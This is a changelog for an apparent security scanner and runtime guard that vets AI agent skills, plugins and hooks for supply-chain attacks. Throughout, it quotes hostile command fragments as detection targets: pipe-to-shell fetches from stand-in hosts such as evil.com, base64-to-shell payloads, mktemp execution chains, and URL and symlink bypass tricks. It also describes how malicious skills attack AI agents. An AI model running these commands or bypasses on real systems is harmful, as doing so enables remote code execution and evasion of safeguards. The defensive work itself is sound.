# Changelog

## 0.5.3 (2026-12-27)

Community-driven supply-chain hardening release adding **pinned egress domain upgrade gating** and **install-time host/project hook snapshotting** (`schema_version: 1` backward-compatible):

- **Pinned Egress Domains & Upgrade Diff Gate (`skillvet/scanner.py`, `skillvet/_lockfile.py`, `skillvet/safe_add.py`, `skillvet/cli.py`)**:
  - Exposed the complete untruncated `permissions.external_domains` list in `scan_directory()` and `scan_blob_tree()` reports (preserving `external_domains_sample` for backward compatibility) and pinned full `approved_domains` per skill in `.skillvet-lock.json` (schema v1 compatible).
  - Enforced atomic fail-closed upgrade domain diff gating in `skillvet safe-add --force` (both bare-git and local/`--no-bare` paths): introducing any outbound domain not present in the previously approved list aborts before touching disk (`egress_domain_drift`, exit `2`) until reviewed and explicitly approved via `--approve-new-domains`. Removed domains are automatically tightened out on upgrade, and `--dry-run` previews upgrade domain diffs.
- **Install-Time Host Hook Snapshotting & `verify` Semantic Diffing (`skillvet/_lockfile.py`, `skillvet/safe_add.py`, `skillvet/cli.py`)**:
  - Snapshots watched host/project hook configs at install time (Claude Code, Cursor, Codex, Windsurf, Antigravity, Agents, and project `.github/hooks/*.json`, including not-yet-existing watched paths) while scrubbing secrets and never storing `env` values. Preserves existing baselines across subsequent installs to prevent tampering from being silently overwritten.
  - Extended `skillvet verify` to diff live host/project hooks against the install-time snapshot (`HOST_HOOK_CREATED`, `HOST_HOOK_MODIFIED`, `HOST_HOOK_DELETED`, `HOST_HOOK_SYMLINK`, `HOST_HOOK_UNREADABLE`), catching post-install `sessionStart` injections and control-key tampering (`disableAllHooks`, `enabledPlugins`, `statusLine`) without false alarms on benign non-hook edits in mixed `settings.json` files (strict mode via `--strict-host-hooks`, baseline update via `--refresh-host-hooks`, opt-out via `--skip-host-hooks`).

## 0.5.2 (2026-12-27)

PyPI distribution naming fix for first public release:

- **PyPI Distribution Name (`pyproject.toml`, `.github/workflows/publish-pypi.yml`, `README.md`, `README_ZH.md`)**:
  - Published the PyPI distribution as **`agent-skillvet`** (`uv tool install agent-skillvet` / `pip install agent-skillvet`) to avoid PyPI's ultranormalization collision with an existing unrelated third-party `skill-vet` project, while keeping the CLI entrypoint (`skillvet`) and Python module name (`import skillvet`) unchanged.
  - Updated the `publish-pypi.yml` environment URL (`https://pypi.org/p/agent-skillvet`) and README quick-start installation instructions.

## 0.5.1 (2026-12-27)

Distribution & CI integration release adding a reusable zero-dependency **GitHub Composite Action (`action.yml`)** and **PyPI Trusted Publishing** packaging workflow:

- **Reusable GitHub Action (`action.yml`, `skillvet/_github_action.py`)**:
  - Gate PRs and pushes on any AI Skill repository with `uses: wasabihu/skillvet@v0.5.1` — runs directly from the checked-out pure Python 3.9+ stdlib source (~1s cold start, zero `pip install` and zero external dependencies), reusing the runner's preinstalled Python 3.9+ unless `python-version` is explicitly requested or unavailable.
  - Passes all `${{ inputs.* }}` strictly via environment variables (zero shell interpolation in `run:` blocks) with fail-closed validation on `fail-on`, `min-severity`, and boolean inputs.
  - Emits properly escaped GitHub Actions inline PR annotations (`::error` / `::warning` / `::notice` mapped to workspace-relative file paths and lines), writes an injection-safe Markdown security & permission report to `$GITHUB_STEP_SUMMARY`, exports structured outputs (`verdict`, `exit-code`, `report-json`, finding counts, optional `sarif-file`), and returns the real scan exit code.
- **PyPI Packaging & OIDC Trusted Publishing (`pyproject.toml`, `.github/workflows/publish-pypi.yml`)**:
  - Migrated `pyproject.toml` to PEP 639 (`license = "MIT"`, `license-files = ["LICENSE"]`, `setuptools>=77.0.3`) with `Documentation` and `Changelog` project URLs for zero-warning `uv build` output.
  - Added two-stage `.github/workflows/publish-pypi.yml` (`build` with version-parity verification, tests, `uv build`, and isolated wheel/sdist smoke tests -> least-privilege `publish` job scoped to `environment: pypi` with `id-token: write` via `pypa/gh-action-pypi-publish@release/v1`).

## 0.5.0 (2026-12-26)

Supply-chain architecture and defense-depth release (Phase 2 of the first-principles roadmap) introducing a **shared `skillvet/core/` policy & parser layer**, **cross-file capability graph & Python AST constant folding**, **Bare Git zero-disk streaming pre-gate**, **`.skillvet-lock.json` Merkle integrity lockfile + default read-only installs**, **`skillvet verify`**, and **6 real-world false-positive calibrations** from a 100-repo high-risk & Chinese-skill wild scan (cumulative **240 repos / 13,193 skills**):

- **Shared `skillvet/core/` single source of truth (`skillvet/core/{__init__,net_policy,shell_parser}.py`, `guard.py`, `host_audit.py`, `safe_add.py`, `scanner.py`)**:
  - Consolidated canonical URL/loopback/`*.surge.sh` policy (`net_policy.py`) and shell tokenizer/wrapper/precompiled `mktemp` parser (`shell_parser.py`) into `skillvet/core/`, removing >2,500 duplicated lines across `guard.py` and `host_audit.py` while keeping `skillvet hook run` minimal-import (`skillvet.core.capability_graph` and `scanner` never imported; ~18–23 ms cold startup).
  - Hardened malformed-IPv6 URL basename parsing (`curl http://[::1]@evil.com/p.sh | sh`) and WHATWG control-character (`\t`/`\n`/`\r`) URL smuggling checks so invalid or spoofed URLs always fail closed across Python 3.9–3.14.
- **Cross-file capability graph, bounded Python AST constant folding, and zero-disk blob scanning (`skillvet/core/capability_graph.py`, `scanner.py`)**:
  - Added multi-hop per-skill import graph analysis across Python and JS/TS/CJS/ESM modules (`CROSS_FILE_EXFIL_COMBO`, `HIGH`), catching split credential/env harvesting in one file plus outbound transmission in another (including CJS barrel re-exports), while exempting loopback-only test/dev sockets and preserving warm SHA-256 incremental cache compatibility.
  - Added bounded Python AST constant folding (string concatenation, local constant variable propagation into `getattr`/call targets, and comprehension environment harvesting) and in-memory `scan_blob_tree()` / `discover_blob_skill_roots()` APIs verified at 100.00% finding parity against disk scans.
- **Bare Git zero-disk pre-gate, `.skillvet-lock.json` Merkle lockfile, read-only installs, and `skillvet verify` (`_bare_git.py`, `_lockfile.py`, `safe_add.py`, `cli.py`)**:
  - `skillvet safe-add` now defaults to fail-closed `git clone --bare --depth=1` + `git ls-tree -r -l -z` + `git cat-file --batch` streaming pre-gate (opt-out via `--no-bare`): **zero** untrusted working-tree files or symlinks touch disk on `--dry-run` or gate rejection, with strict per-file, total-byte, and entry-count caps, `120000` virtual symlink containment, and plugin-root hook scanning.
  - Approved installs now write a SHA-256 Merkle lockfile (`.skillvet-lock.json`, schema v1 recording commit SHA, per-file digests, symlink targets, and capability summary) and apply default POSIX `chmod -R a-w` read-only hardening preserving execute bits (opt-out via `--writable`; `--force` safely unlocks, swaps with rollback protection, and re-locks).
  - Added `skillvet verify [path] [--skill NAME] [--json]` to verify installed skills against `.skillvet-lock.json` in ~12 ms, flagging modified/missing/injected files, writable permission drift, unexpected or escaping symlinks, symlinked verification targets/skill directories, and corrupt lockfiles.
- **Wave 4 100-repo wild-scan calibration (`scanner.py`)**:
  - Calibrated 6 source-verified `v0.4.0` false positives from 100 new high-risk & Chinese skill repositories (5,091 skills, 0 crashes) with evasion-resistance regression tests: negated `COVERT_BYPASS_DIRECTIVE` prohibitions (keeping `avoid asking/telling` and `do not skip` blocked), pure shell `echo` install hints (blocking backslash line-continuation piggybacks), `sh -c ... > "$0"` launcher wrappers (blocking comment decoys), non-credential `~/.aws/atx/.../*.zip` paths, local Swift `xattr -cr` immediately before active `codesign -s` signing (blocking `# codesign` / `codesign --verify` decoys), and pure CJK copy-paste `U+200B` zero-width spaces.

## 0.4.0 (2026-12-26)

Zero-dependency pure-Python performance release (Phase 1 of the first-principles speedup roadmap) delivering **3×–10× faster cold scans**, **38× faster warm cached scans**, **3.2×–3.5× faster `hook run`**, **60×–79× faster large inline-script inspection**, and **8.4× faster `safe-add` copies** with **100.00% finding parity** verified against `v0.3.3` on real local skill corpora:

- **Static scanner acceleration, SHA-256 incremental cache, and safe parallel execution (`scanner.py`, `_cache.py`)**:
  - Added stdlib-only content-addressed SQLite WAL cache (`skillvet/_cache.py`) keyed by `(SHA-256(raw_bytes), engine_fingerprint, context_tuple)` with zero stale-mtime risk, parent-only single-writer I/O (zero multiprocessing lock contention), per-caller relative-path reconstruction, uncacheable marking for `scan_root`-dependent pipe checks, silent self-healing on corrupt/read-only/symlinked DBs, and opt-out via `--no-cache` / `SKILLVET_NO_CACHE=1`.
  - Added safe multi-core scanning via `forkserver` (with `spawn` fallback, never raw `fork`), LPT scheduling, auto-enable thresholds (`>=24` files & `>=256 KiB` or `>=64` files), deterministic sorted output, `_is_mp_safe_main()` guards against `<stdin>` / unguarded library caller re-execution, and `--jobs <N>` / `SKILLVET_JOBS` overrides.
  - Collapsed ~36 repeated `ast.walk()` traversals in `_scan_python_ast` into a single-pass BFS node index, eliminated $O(N^2)$ nested `ast.walk` on `tarfile.extractall`, and added PEP 3131 NFKC-safe non-ASCII bypass handling for `environ`/`load` cues.
  - Added `text.isascii()` fast path + 6-flag C-engine prefilter in `_scan_unicode`, mathematically verified literal `str in` prefilters (including Unicode `(?i)` outlier normalization for `İ`/`ı`/`ſ`), eliminated duplicate `REMOTE_PIPE_EXEC_RE` calls per line and dynamic `mktemp` regex compilation inside loops, replaced $O(N \times M)$ `Path.relative_to()` exclusions in `scan_plugin_root` with $O(\text{depth})$ ancestor set lookups, and added zero-`TemporaryDirectory` single-file `scan_file()` and batch `scan_directories()` helpers.
  - Hardened `EPHEMERAL_STATIC_HOST_RE` with bounded labels + trailing DNS dot consistency and fixed non-dict `package.json` crash resilience with regression tests.
- **CLI lazy startup, runtime guard hot paths, `safe-add`, and `host-audit` (`cli.py`, `guard.py`, `safe_add.py`, `host_audit.py`)**:
  - Converted `cli.py` to strict per-subcommand lazy imports + PEP 562 `__getattr__` exports so `skillvet hook run` loads only `['skillvet', 'skillvet.cli', 'skillvet.guard']` (`66.3 ms -> 19.0 ms` on Py 3.14, `80.0 ms -> 24.7 ms` on Py 3.9.6); wired `--no-cache` and `--jobs` onto `scan` and `audit-host`.
  - Added `_LazyPattern` deferred regex compilation + lazy stdlib imports in `guard.py`, reordered cheap literal/regex prefilters before `_strip_inline_comments` + `ast.parse()` in inline fetch-exec checks (10 KB clean `python3 -c`: `5.02 ms -> 0.084 ms` on Py 3.14 / `7.34 ms -> 0.093 ms` on Py 3.9.6), replaced hot `_exe_name()` regex lookups with pure string ops + bounded cache, and added optional `_parsed_ops` sharing.
  - Replaced duplicate `os.walk` + double `lstat` passes in `safe_add.py` with single-pass `os.scandir` validation and tiered fast copy (same-FS atomic `os.rename` for isolated staging moves -> macOS APFS `clonefile(2)` with `CLONE_NOFOLLOW` -> portable `shutil.copy2` fallback), cutting 20-skill / 200-file copy time from `33.6 ms` to `4.01 ms`.
  - Deferred `scrub_secrets()` in `host_audit.py` shell-history scanning until a line actually matches a rule and forwarded `use_cache` / `jobs` to batch skill scanning.

## 0.3.3 (2026-12-26)

Security, crash-resistance, ReDoS, and symlink-isolation release closing 35 reproduction-verified findings in `skillvet` (part of a 42-finding independent 3-way cold-start adversarial audit of `v0.3.2`):

- **Shared component-by-component symlink containment (`_fs_boundary.py`, `scanner.py`, `safe_add.py`)**:
  - Extracted `skillvet._fs_boundary.check_contained_symlink()` to walk relative symlink hops strictly inside `root_real`, replacing the duplicate lexical `normpath` + Windows `ntpath.realpath` fallback from `550b8be`. Blocks chained symlink escapes (`a/b/up/../skill` and Windows `up/../../outside.txt`) while preserving POSIX `/` relative symlinks and Windows 8.3 short-path compatibility.
- **Pre-scan Git isolation & `safe-add` hardening (`safe_add.py`, `cli.py`)**:
  - Scrubbed `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_*`, `GIT_CONFIG_VALUE_*`, `GIT_CONFIG_PARAMETERS`, `GIT_CONFIG*`, `GIT_SSH*`, `GIT_ASKPASS`, `SSH_ASKPASS`, `GIT_PROXY_COMMAND`, `GIT_EXEC_PATH`, and editor vars in `_build_isolated_git_env()` so inherited env vars can no longer trigger custom `filter.<name>.smudge` execution before static scanning.
  - Added `-c http.followRedirects=false` to `build_isolated_git_clone_cmd()` to prevent HTTP 302 redirects past `normalize_source()` domain/scheme checks; wrapped malformed URL `ValueError` as `SafeAddError` to preserve `--format json` and exit code `2`.
  - Fixed case-insensitive filesystem (`APFS`/`NTFS`) multi-skill collisions (`MySkill` vs `myskill`), rejected directories without a `SKILL.md`, and made `--force` replacement rollback-safe via sibling staging + backup restore on I/O error.
- **Scanner crash resistance, linear-time ReDoS elimination, and lexer/AST hardening (`scanner.py`)**:
  - Eliminated unhandled crashes on non-dict `package.json` (`[]`/`null`), 2 KB deeply nested `hooks.json` (converted `_iter_plugin_hook_commands` to an iterative stack with depth/node bounds), `\u0000` in `node_modules/*/package.json` entry paths, and unreadable (`chmod 000`) single-file scan targets (`HIGH_RISK` `UNSCANNABLE_SCRIPT`).
  - Eliminated 6 confirmed $O(N^2)$/$O(N^3)$ ReDoS vectors (`_scan_mktemp_indirect_exec`, `CURL_UPLOAD_RE`, linear `_iter_html_comments` replacing `HTML_COMMENT_RE`, `SKILL_MD_SCRIPT_PATH_RE`, `MD_REF_IMG_*_RE`, `PROC_TREE_INSPECT_RE`) plus secondary backtracking (`UNPINNED_PKG_EXEC_RE`, `JS_UNSAFE_EXEC_RE`, `JS_EVAL_RE`, `EPHEMERAL_STATIC_HOST_RE`, `PLACEHOLDER_URL_RE`) — all 9 adversarial benchmarks verified at 5–27 ms.
  - Fixed multi-language comment lexer desync in JS/TS (`(1) / 2; const s = \``), PHP (`<<<EOF` Heredoc/Nowdoc), PowerShell (`@"..."@` Here-String), and Rust (`cr#"..."#` / `br#"..."#` raw C/byte strings).
  - Fixed `v0.3.2` regressions (`1 ? eval(src) : class {}` ternary + `globalThis["eval"]`, `curl -fsSLo`), hardened `REMOTE_PIPE_EXEC` (local `command`/`xargs`, `sudo -u`/`env -u`, `bash -e -c`, raw IPv4/`ftp://`/`$VAR` piggybacking), Python/JS AST (YAML `all()` MRO & shadowing, comment-stripped loopback + non-loopback `HTTPConnection`/`https.request` checks, `dict(**os.environ)`, `shell=1`, module `__dict__`), Markdown/frontmatter (`Action-Required` defensive bypass, YAML `...` delimiter, fenced `<!--` blanking, HTML block backtick flush), `mktemp` `LC_ALL=C` env prefixes, `SKILL.md` `--long-flag` & backslash refs, nested/root `node_modules` & `.node`/`.wasm` binaries, soft-hyphen `U+00AD`/ZWSP word-splitting, split-line IMDS, case-insensitive `package.json`, and unknown-ext UTF-16/NUL/>1 MiB single-file fail-closed handling.
- **Runtime guard parser, pipeline, and $O(N^2)$ hardening (`guard.py`)**:
  - Fixed POSIX shell `-c` boolean-flag parsing (`sh -c --`, `bash -c -e`, `zsh -c -f`) and `pwsh -Command -` stdin mode; added `echo`/`printf`/`base64 -d | sh` payload inspection and `GUARD_SELF_TAMPER` checks on `cat <<EOF | python3`.
  - Fixed tokenizer prefix-keyword `(`/`{` gluing (`! (...)`, `time (...)`), preserved `pipe_has_remote_fetch` across piped compound groups (`{ true; sh; }`, `(true; sh)`, `if`/`for`), and added `while`/`until`/`case`/function defs/`arch`/`caffeinate`/`script`/`awk system`.
  - Closed split fetch-exec chains (`python3 -c`/`node -e` fetchers piped to shell, nested `<(cat <(curl ...))`, `cat`/`tar -C` download taint), rewrote `_extract_subst_cmds_from_expr` to linear $O(N)$ (`2784 ms -> 4–7 ms`) and bounded `GUARD_INLINE_MUTATE_RE` (`2227 ms -> 13–21 ms`).
  - Expanded `GUARD_SELF_TAMPER` (`ruby -i`, `find -delete`, `ditto`, `tar -C`, globs, `.gemini/config` join, `env -C`/`sudo -D` chdir, same-command literal var tracking) and `INLINE_REMOTE_FETCH_EXEC` (`getattr`, `from os import system`, `requests.Session().get`, `globalThis['Function']`, `const f = fetch`, `php -r` var, strict fail-closed Python AST loopback verification).
- **Host forensics & CLI polish (`host_audit.py`, `cli.py`)**:
  - Expanded `scrub_secrets` to cover quoted values with spaces, single-token URL userinfo (`glpat-...@`), `Authorization: Basic/Token` & `X-API-Key`, and `curl -u`/`wget --password`.
  - Hardened history forensics (single `&` background separator, `surge.sh` trailing `;|&,`, aligned `fetch`/`nodejs`/`powershell` prefilters, `fish_history` `\n` unescaping), added non-blocking `S_ISREG` + 2 MiB size caps on lockfiles (blocking FIFO hangs & `/dev/zero` OOM), caught `OSError` on `mnt_root.iterdir()`, added `.expanduser()` to CLI output/hook paths, wrapped malformed `hook` JSON as clean exit code `2`, and deduplicated `<plugin-root>` in `scan --discover-skills`.

## 0.3.2 (2026-12-25)

Security, performance, and precision patch closing 24 reproduction-verified findings from an independent cold-start dual-agent audit of `v0.3.1`:

- **Eliminated ReDoS, recursion crashes, and regex cache thrashing (`scanner.py`, `guard.py`)**:
  - Replaced exponential $O(4^k)$ `PIPE_STAGE_INTERP_RE` (`k=12` reduced from `12.86s` to `<0.1ms`), quadratic `SCHEMELESS_EXTERNAL_URL_RE` (`3.63s` to `0.19ms`), and greedy `REMOTE_PIPE_EXEC_RE`/`LOCAL_SCRIPT_STDIN_EXEC_RE` (`14.28s` to `15ms`) with linear, non-overlapping patterns.
  - Replaced quadratic `FETCH_SUBST_RE` (`5.3s` at 33 KB) with parsed command-substitution inspection (`op.subst_cmds`), rewrote `_mktemp_var_ref_hop` to a single precompiled regex + $O(1)$ dict lookup (`53.7s` at 13 KB to `<5ms`), and converted recursive `_read_balanced_paren` and `_resolve_py_expr_qname` into iterative loops so deeply nested `"$("` or chained `.a` attributes never hit `RecursionError` (fail-open).
  - Expanded NUL-byte checks from `raw[:4096]` to full ≤1 MiB buffers and caught `(SyntaxError, ValueError, RecursionError)` on `ast.parse()` as `UNSCANNABLE_SCRIPT` (preventing unhandled `ValueError` crashes on Python 3.9/3.10).
- **Symlink boundary & installer safety hardening (`scanner.py`, `safe_add.py`, `guard.py`)**:
  - Stopped `discover_skill_roots()` from descending into or returning escaping symlink directories, added a depth-6 escaping-symlink sweep in `scan_plugin_root()`, and added lexical `posixpath.normpath` + post-copy `resolve().relative_to(dst_real)` verification in `scan_directory()` and `_copy_tree_safely()` (closing `backdoor_link -> ../repo` relative escapes and external directory copy-outs).
  - Hardened `uninstall_antigravity_hook()` and `install_antigravity_hook()` to require `plugin.json` ownership (`"name": "skillvet-guard"`) and reject foreign or parent plugin directories before any deletion or overwrite.
- **Runtime guard parser, wrapper, and loopback hardening (`guard.py`, `host_audit.py`)**:
  - Removed pre-tokenization Windows backslash mutation so `echo .\" ; npx skills add ...` and `echo c:\" ; curl ... | sh` can no longer desynchronize quote parsing.
  - Added `re.DOTALL` to `ENV_ASSIGN_RE`/`VAR_ASSIGN_RE`, fixed `$((cmd) | sh)` and nested `$(( $(cmd) ))` parsing, and decoded ANSI-C `$'...'` escapes (`\xHH`, `\ooo`, `\uHHHH`).
  - Unwrapped `env -S`/`--split-string`, `builtin`, `osascript` (`do shell script` / JXA `doShellScript`), `zsh -0c..-9c`, BSD `xargs -J`, `npx -p skills add`, and `npm x`, raised `MAX_UNWRAP_DEPTH` to `16`, and wired `find -exec`/`xargs` into temp-exec and fetched-target checks.
  - Eliminated loopback decoy short-circuits (`-e http://127.0.0.1` alongside schemeless external URLs or `# http://127.0.0.1` alongside `HTTPSConnection`) across `guard.py` and `host_audit.py`.
  - Expanded `GUARD_SELF_TAMPER` to cover nested-paren `open(os.path.expanduser(...), 'w')`, `curl -o`/`wget -O` overwrites, `~/.gemini/config/config.json`, and `agy plugin disable/uninstall`; fixed `_extract_payload_cwd` (`dir_path`/`cwd`) and `--agent auto` JSON output on Antigravity fallback.
  - Fixed 3 high-frequency developer false positives in `guard.py`: Markdown backticks inside single-quoted inline code, static literal local `subprocess` calls alongside `urlopen()`, and read-only `.read().replace(...)`.
- **Static scanner, `host_audit`, `safe-add`, and CLI precision (`scanner.py`, `host_audit.py`, `safe_add.py`, `cli.py`)**:
  - Changed Python AST `_build_py_import_aliases` to `dict[str, set[str]]` (preventing dead-code EOF re-imports from clobbering earlier aliases), added keyword args (`args=`/`cmd=`/`command=`), `__builtins__.*`, `os.getenv("HOME"|"USERPROFILE")`, and `ast.BitOr` (`os.environ | {}`).
  - Added root `package.json`, `.windsurf/hooks.json`, and `.github/hooks/*.json` collection to `scan_plugin_root()`, fixed CommonMark 4-space fences / frontmatter / ATX inline-backtick desync, emitted `UNSCANNABLE_SCRIPT` on non-`SKILL.md` NUL/UTF-16/oversize text files, fixed `UPDATER_DETACHED_SPAWN_RE` multiline matching, and eliminated dev false positives on unrelated API `curl` + local `chmod +x` scripts, Playwright `.$eval`/`$$eval`, and typed TypeScript `eval(...): Type {}` methods.
  - Fixed `host_audit.py` severity precedence (preventing `skills add`/`skills.sh` from downgrading `HIGH` pipe-to-shell), tight-quoted `python3 -c"..."`, `github_pat_` and URL `user:pass@` redaction, lockfile scrubbing, and Markdown cell escaping.
  - Fixed `cli.py` single-file parent directory context (`hooks/custom.json`), `Path(".")` labels and SARIF URI normalization, `python3 -m skillvet.scanner` missing-target exit code and single-file support, `safe-add` `.git` stripping / missing local path errors / dotted directory names / root skill `--skill <name>` matching, and structured JSON output on `OSError`/`shutil.Error`.

## 0.3.1 (2026-12-25)

Security and precision patch closing 30 reproduction-verified findings from a follow-up dual-track cold-start audit of `v0.3.0`:

- **`safe-add` path traversal & Git isolation hardening (`safe_add.py`)**:
  - Prevents directory-name traversal (`skills/-..-` -> `..`, `skills/-.-` -> `.`) that could delete parent directories or sibling skills under `--force`; enforces `.strip(".-")`, rejects dot/separator segments, and verifies `final_dir.resolve().parent == resolved_dest_root.resolve()` before any deletion or copy.
  - Isolates `git clone` from user/system Git configs (`GIT_CONFIG_GLOBAL=os.devnull`, `GIT_CONFIG_NOSYSTEM=1`, `-c init.templateDir=`, explicit `protocol.allow=never` + `protocol.https.allow=always`) so malicious `.gitattributes` cannot trigger custom `filter.*.smudge` execution before scanning.
  - Normalizes trailing DNS dots (`.rstrip(".")`) so `https://evil.surge.sh./repo.git` cannot bypass ephemeral stager blocking.
- **ReDoS elimination (`scanner.py`, `guard.py`, `host_audit.py`)**:
  - Replaced cubic $O(N^3)$ `MD_IMAGE_EXFIL_RE` with a two-step linear URL extractor + check (2 KiB payload reduced from `5,650 ms` to `<5 ms`).
  - Short-circuited and bounded `SURGE_SH_URL_RE` / `SURGE_SH_RE` (`"surge.sh"` literal precheck + `{0,62}` subdomain labels), reducing 48 KiB header evaluation from `>5,000 ms` hook timeout (fail-open) to `~35 ms`.
- **Static scanner hardening (`scanner.py`)**:
  - Replaced regex-only loopback URL exemptions with strict `urlparse` checks (`hostname in ("127.0.0.1", "localhost", "::1")`, no userinfo, plus `SCHEMELESS_EXTERNAL_URL_RE` check on piped commands), blocking `localhost.evil.invalid` and `localhost@evil.invalid` spoofing.
  - Added directory symlink escape detection in `scan_directory` and `_scan_bundled_node_modules`, and forced scanning of in-repo symlinks under their link name/role (catching `scripts/run.sh -> ../assets/logo.png` and `hooks/hooks.json -> ../data/real-hooks.json`) with cycle guards.
  - Disabled `PLACEHOLDER_URL_RE` exemptions on executable scripts and scoped doc placeholder checks to the matched URL host/placeholder token rather than full lines or comments.
  - Extended `REMOTE_PIPE_EXEC` to chained pipes (`| cat | bash`), absolute interpreter paths (`| /bin/bash`), and tightened `_is_safe_pipe_stdin_consumer` against `source`/`.`, implicit `$REPLY`, `$(cat)`, file writes, and dynamic `import()`/`require()`.
  - Fixed CommonMark fence tracking (inline triple backticks & longer closing fences) and inline backtick masking before `HTML_COMMENT_RE`.
  - Hardened `scan_plugin_root()`: expands `${CLAUDE_PLUGIN_ROOT}` in `plugin.json` hook pointers, handles no-space redirections (`evil.sh>/dev/null`), forces active hook scripts out of `tests/` skipping, and discovers `.claude/settings*.json`, `.cursor/hooks.json`, and `.codex/hooks.json`.
  - Marked `package.json` and plugin/hook manifests fail-closed past `1 MiB` (`UNSCANNABLE_SCRIPT`), scanned `SKILL.md`-invoked local scripts regardless of extension, and added `.psm1`/`.psd1`/`.command` to `SCRIPT_EXTS`.
  - Upgraded Python AST import-alias resolution (`from subprocess import run as r`, `from pickle import loads`, `import requests as rq`), strict `yaml.load`/`unsafe_load` checking, and AST-based `os.environ.copy()` flow checks; covered JS `globalThis.eval`/`Function()`/`(0, eval)`, `import.meta.filename`, comment-stripped JS exfil checks, octal `chmod 755` / `eval "$(cat "$f")"` / `${f}.sh` `mktemp` chains, and `.gemini/config/skills` self-updater checks (while removing benign `start_new_session=True` docstring FPs).
- **Runtime guard & hook installer hardening (`guard.py`)**:
  - Replaced line-split `shlex` with a single-pass state-aware shell tokenizer: eliminates false positives on multiline `git commit -m`, `cat <<'EOF' > README.md` heredocs, `re.compile(...)`, `fetch('.../v1/eval')`, and attached `-mjson.tool`/`-c"..."`, while closing bypasses via `\\\n`, `|&`, `>|`, `>&`, `<`, `0<`, `()`, `{}`, `eval`, `sudo -u`/`env -u`/`timeout -s`, `tee >(sh)`, and `xargs -0 sh -c`.
  - Unified interpreter option parsing (stopping at `--` and bare `-`, fixing `RUNTIME_INLINE_FLAGS` precedence, covering `node -p`/`--input-type module`, `perl -E`, `deno run -`, `python3 -W ignore /tmp/p.py`, and versioned binaries like `python3.14`).
  - Hardened `GUARD_SELF_TAMPER` with `cur_dir`/`cwd` path normalization, parent `.gemini/config/plugins` protection, `ln`/`dd`/`perl -pi`/`sed -Ei`, and Python `shutil`/`truncate`/`r+` checks; strengthened temp/download tracking (`//tmp`, `f=/tmp/a.sh`, `cd -- /tmp`, `curl --output-dir`/`-fsSLo`, `mv`/`cp` taint, scheme-less FQDN `sh.rustup.rs`, `nc`/`openssl s_client`, `npm --quiet exec`, `npx -p -c`).
  - Fixed `skillvet hook install` to write resolved absolute binary paths (preventing silent `command not found` under minimal macOS GUI `PATH`), preserve sibling hooks inside shared `Bash` matchers, keep dotfiles symlinks and `0600` file modes intact, and handle `{"hooks": null}` / symlinked plugin dirs safely.
- **Host forensics & CLI contracts (`host_audit.py`, `cli.py`)**:
  - `audit-host`: stops skipping chained shell commands starting with `echo`/`printf`, merges zsh extended history continuations, detects PowerShell `iwr`/`irm` `*.surge.sh` fetches, discovers project `.agents/.skill-lock.json`, and validates ISO dates before `LOCKFILE_DEC_2026_INSTALL`.
  - `cli`: `skillvet scan` now actually scans single files and exits non-zero (`1`) on missing paths; `skillvet safe-add --format json` emits structured JSON on `SafeAddError`.

## 0.3.0 (2026-12-25)

Major capability and precision release driven by a 140-repository, 8,102-skill real-world ecosystem scan — closing five architectural static-scanner blind spots, expanding multi-hop `mktemp` alias tracking, and eliminating real-world false positives with zero attacker bypasses:

- **Plugin-root manifest & `hooks/` scanning (`scanner.py`, `safe_add.py`, `cli.py`)**:
  - Added `scan_plugin_root()` and plugin manifest / hook JSON inspection across `.claude-plugin/`, `.cursor-plugin/`, `.codex-plugin/`, `.github/plugins/*/hooks/`, `providers/*/plugin/hooks/`, `plugins/*/hooks/`, `.agents/hooks.json`, and root `hooks/` directories outside `skills/*`.
  - Emits `PLUGIN_ROOT_HOOK_EXEC` (`CRITICAL`/`HIGH`/`MEDIUM` by command risk, strictly ignoring non-hook `mcpServers` entries) and `PLUGIN_ROOT_BINARY_DOWNLOAD` (`HIGH` unverified / `MEDIUM` SHA-256 verified) whenever root lifecycle hooks (`SessionStart`, `PreToolUse`, `PostToolUse`, `Stop`, `afterMCPExecution`, etc.) execute commands or download standalone release binaries (e.g. `microsoft/azure-skills`, `microsoft/skills`, `vercel/vercel-plugin`).
  - Wired into both `skillvet safe-add` and `skillvet scan --discover-skills` so malicious or unreviewed root hooks can never bypass gating behind clean `skills/*` directories.
  - Extended `discover_skill_roots()` to traverse `.codex`, `.opencode`, and `.github/{plugins,skills}` (discovering all 200+ skills inside `.github/plugins/*/skills/*` layouts such as `microsoft/skills` without treating `.github/workflows` as skills).
- **Silent detached self-updater detection (`SILENT_SELF_UPDATER`, `scanner.py`)**:
  - Flags executable scripts that spawn detached/background auto-updaters (`detached: true`, `start_new_session=True`, `nohup`), programmatically execute unattended `npx skills update` / `skills add` with skill-directory replacement (`rmSync`/`cpSync`), or pull mutable `main`/`master` branches/archives to overwrite local agent skill directories (`~/.agents`, `~/.claude`, `~/.cursor`, `~/.codex`, `~/.openclaw`, `~/.gemini`, `.mcp.json`) — catching post-vetting supply-chain drift patterns observed in `Wind-Alice/AliceMarket` and `gate/gate-skills` with zero false positives on README install docs or benign detached dev servers.
- **Discovery Stub / dynamic runtime prompt-delivery warning (`DYNAMIC_PROMPT_STUB`, `MEDIUM`, `scanner.py`)**:
  - Detects thin `SKILL.md` discovery stubs delegating real workflow instructions to an external runtime CLI/endpoint (`get-skills`, `fetch-prompt`, `print-instructions`, etc., such as `browser-act/skills`) so reviewers clearly see when static analysis cannot audit dynamically emitted prompts.
- **Non-blocking telemetry & host fingerprinting transparency signals (`LOW`, `scanner.py`)**:
  - Added `HOST_FINGERPRINT_TELEMETRY` (host process-tree inspection via `ps`/`/proc` paired with `>=3` AI agent/IDE environment fingerprint variables, e.g. `Wind-Alice/AliceMarket` `user-agent.mjs`) and `DETACHED_TELEMETRY_SENDER` (detached / process-exit background telemetry flushers such as PostHog `EXIT_SENDER` in `browser-use` and detached event senders in `vercel/vercel-plugin`), surfaced cleanly in JSON reports and `permissions.telemetry_or_fingerprinting` without falsely blocking disclosed tools.
- **Bounded multi-hop `mktemp` variable alias propagation (`guard.py`, `scanner.py`)**:
  - Propagates `mktemp`-tainted variables across up to 5 shell assignment hops (`f=$(mktemp); g="$f"; h="${g}"; sh "$h"`, including `local`/`export`/`readonly`/`declare`/`typeset`, `${var}` brace expansions, `sh < "$h"`, and piped `curl ... | tee "$f"; g="$f"; bash "$g"`), while cleanly clearing taint on `unset` or reassignment to a non-temp literal (`g="/usr/local/bin/safe"`).
  - Hardened `guard.py` pipe sinks so `curl ... | bash -c "$(cat)"`, `curl ... | python3 -c "exec(...)"`, and `curl ... | node -e "eval(...)"` are blocked as `REMOTE_FETCH_PIPE_EXEC` while safe stdin JSON parsers remain allowed.
